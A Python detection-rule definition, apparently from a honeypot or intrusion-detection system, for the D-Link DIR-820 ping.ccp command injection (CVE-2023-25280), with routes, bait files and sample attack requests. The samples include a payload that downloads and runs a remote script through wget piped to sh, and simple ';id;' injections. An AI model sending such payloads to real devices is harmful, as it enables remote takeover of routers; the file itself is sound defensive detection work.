from detection.rules.rule import Rule, Route, Extract, Sample, Bait


class Cve_2023_25280(Rule):

    cve = "CVE-2023-25280"
    description = "D-Link DIR-820 ping.ccp command injection"
    tags = ('kev', 'iot', 'rce')
    # Scanners hit the CGI under several prefixes, so match any path ending in /ping.ccp
    routes = (Route('POST', regex=r'/ping\.ccp(?:\?|$)', extract=Extract('form', 'ping_addr')),)
    # HNAP device info, probed by D-Link scanners. Only GET/HEAD, so HNAP exploits (POST) stay free
    bait = (
        Bait('/HNAP1/', 'dlink/hnap1.xml', content_type='text/xml'),
        Bait('/HNAP1', 'dlink/hnap1.xml', content_type='text/xml'),
    )
    keywords = ('D-LINK', 'DIR-820L')
    samples = (
        Sample('POST', '/ping.ccp',
               body='ccp_act=ping_v4&ping_addr=%24%28wget%20http%3A%2F%2F203.0.113.5%2Fd.sh%20-O-%7Csh%29',
               command='$(wget http://203.0.113.5/d.sh -O-|sh)'),
        Sample('POST', '/cgi-bin/ping.ccp', body='ccp_act=ping_v4&ping_addr=%3Bid%3B', command=';id;'),
        Sample('POST', '/dws/api/ping.ccp?ccp_act=ping_v4', body='ping_addr=%3Bid%3B', command=';id;'),
    )
